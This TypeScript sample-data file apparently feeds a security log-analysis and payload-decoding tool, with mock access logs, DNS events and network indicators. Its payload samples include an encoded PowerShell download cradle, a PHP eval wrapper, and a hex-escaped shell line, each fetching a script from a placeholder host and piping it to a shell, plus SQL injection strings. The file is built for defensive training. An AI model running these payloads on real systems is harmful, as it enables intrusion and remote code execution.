export interface SampleCase {
  id: string;
  label: string;
  description: string;
  fileName: string;
  content: string;
}

export const SAMPLE_CASES: SampleCase[] = [
  {
    id: 'nginx-recon',
    label: 'Nginx Web Recon & Brute Force',
    description: 'Mixed Combined Log Format entries showing same-subnet probes, scanner UAs, and shared CDN traffic.',
    fileName: 'access-sample.log',
    content: `198.51.100.14 - - [28/Dec/2026:14:21:08 +0000] "GET /.env HTTP/1.1" 404 162 "-" "curl/8.4.0"
198.51.100.19 - - [28/Dec/2026:14:21:11 +0000] "GET /wp-login.php HTTP/1.1" 403 198 "http://secure-login-portal.example.com/" "Nikto/2.5.0"
198.51.100.14 - - [28/Dec/2026:14:21:15 +0000] "POST /api/auth HTTP/1.1" 401 94 "-" "python-requests/2.31.0"
104.24.18.77 - - [28/Dec/2026:14:22:02 +0000] "GET /index.html HTTP/1.1" 200 4120 "https://app.example.org/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
104.16.132.229 - - [28/Dec/2026:14:22:09 +0000] "GET /robots.txt HTTP/1.1" 200 64 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
185.220.101.42 - - [28/Dec/2026:14:23:44 +0000] "GET /search?q=1'+OR+1=1-- HTTP/1.1" 400 212 "-" "sqlmap/1.7.11#stable"
203.0.113.55 - - [28/Dec/2026:14:24:01 +0000] "GET /health HTTP/1.1" 200 12 "-" "Go-http-client/1.1"
203.0.113.58 - - [28/Dec/2026:14:24:06 +0000] "GET /metrics HTTP/1.1" 403 140 "-" "Go-http-client/1.1"`,
  },
  {
    id: 'ip-asn-compare',
    label: 'IP & ASN Relationship Matrix',
    description: 'Compare IPv4, IPv6, Cloud/CDN multi-tenant prefixes, and paired vs. unrelated ASNs.',
    fileName: 'network-indicators.txt',
    content: `8.8.8.8
8.8.4.4
1.1.1.1
1.0.0.1
54.162.45.10
54.162.45.22
35.190.24.11
AS15169
AS396982
AS16509
AS14618
AS13335
AS205100
2001:4860:4860::8888
2001:4860:4860::8844
2606:4700:4700::1111`,
  },
  {
    id: 'phishing-hostnames',
    label: 'Lookalike Hostnames & JSON Log',
    description: 'Detect typosquatting, high-entropy DGA candidates, and cross-field JSON log correlation.',
    fileName: 'dns-events.jsonl',
    content: `{"timestamp":"2026-12-28T09:11:02Z","src_ip":"10.20.4.18","hostname":"login-verify.paypa1-security.com","user_agent":"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36"}
{"timestamp":"2026-12-28T09:11:19Z","src_ip":"10.20.4.22","hostname":"paypal-security.com","user_agent":"Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36"}
{"timestamp":"2026-12-28T09:12:41Z","src_ip":"10.20.4.18","hostname":"xq94kz7m2pv8t1n.biz","user_agent":"python-requests/2.32.2"}
{"timestamp":"2026-12-28T09:13:05Z","src_ip":"192.168.10.5","hostname":"auth.company-portal.co.uk","user_agent":"Mozilla/5.0 (X11; Linux x86_64; rv:127.0) Gecko/20100101 Firefox/127.0"}
{"timestamp":"2026-12-28T09:13:18Z","src_ip":"10.20.4.18","hostname":"paypaI-security.com","user_agent":"curl/8.5.0"}
{"timestamp":"2026-12-28T09:14:00Z","src_ip":"172.16.40.9","hostname":"api.company-portal.co.uk","user_agent":"Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 Version/17.5 Mobile/15E148 Safari/604.1"}`,
  },
];

export interface PayloadSample {
  id: string;
  label: string;
  description: string;
  payload: string;
}

/**
 * Benign, strictly educational training samples using RFC 5737 TEST-NET
 * addresses (198.51.100.x) and example.com domains.
 */
export const PAYLOAD_SAMPLES: PayloadSample[] = [
  {
    id: 'ps-encoded',
    label: 'PowerShell -EncodedCommand (UTF-16LE)',
    description: 'Harmless mock download-cradle syntax encoded as PowerShell Base64 UTF-16LE.',
    // UTF-16LE Base64 of: IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.25/stage.ps1')
    payload:
      'powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIANQAvAHMAdABhAGcAZQAuAHAAcwAxACcAKQA=',
  },
  {
    id: 'double-url-sqli',
    label: 'Double URL-Encoded SQLi Request',
    description: 'WAF-evasion style double percent-encoded query fragment from a web log.',
    payload: '/items.php?id=1%2520UNION%2520SELECT%2520username%252Cpassword%2520FROM%2520users--',
  },
  {
    id: 'php-base64',
    label: 'PHP base64_decode Wrapper',
    description: 'Obfuscated PHP snippet commonly captured in web server intrusion logs.',
    // Base64 of: system("curl http://example.com/check.sh | sh");
    payload: '<?php eval(base64_decode("c3lzdGVtKCJjdXJsIGh0dHA6Ly9leGFtcGxlLmNvbS9jaGVjay5zaCB8IHNoIik7")); ?>',
  },
  {
    id: 'hex-shell',
    label: 'Hex-Escaped Shell Command',
    description: 'POSIX shell command obfuscated with \\xNN byte escapes.',
    payload: '\\x63\\x75\\x72\\x6c\\x20\\x68\\x74\\x74\\x70\\x3a\\x2f\\x2f\\x31\\x39\\x38\\x2e\\x35\\x31\\x2e\\x31\\x30\\x30\\x2e\\x34\\x32\\x2f\\x62\\x69\\x6e\\x20\\x7c\\x20\\x2f\\x62\\x69\\x6e\\x2f\\x73\\x68',
  },
  {
    id: 'jwt-sample',
    label: 'JSON Web Token (JWT)',
    description: 'Sample bearer token from authentication logs decoded statically without verification.',
    payload:
      'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbmFseXN0LTAwMSIsInJvbGUiOiJyZWFkb25seSIsImlzcyI6ImV4YW1wbGUuY29tIiwiaWF0IjoxNzY2OTAwMDAwfQ.signature_placeholder_not_verified',
  },
];

